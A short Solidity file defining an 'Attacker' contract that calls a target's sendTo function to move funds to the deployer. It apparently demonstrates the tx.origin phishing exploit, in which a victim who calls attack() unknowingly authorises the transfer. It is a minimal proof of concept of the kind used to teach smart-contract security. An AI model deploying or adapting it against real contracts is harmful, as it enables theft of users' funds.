pragma solidity ^0.4.24;

interface IMyContract {
    function sendTo(address receiver, uint amount) external;
}

contract Attacker {
    IMyContract public target;
    address public beneficiary;

    constructor(address _target) public {
        target = IMyContract(_target);
        beneficiary = msg.sender;
    }

    function attack(uint256 amount) public {
        target.sendTo(beneficiary, amount);
    }
}
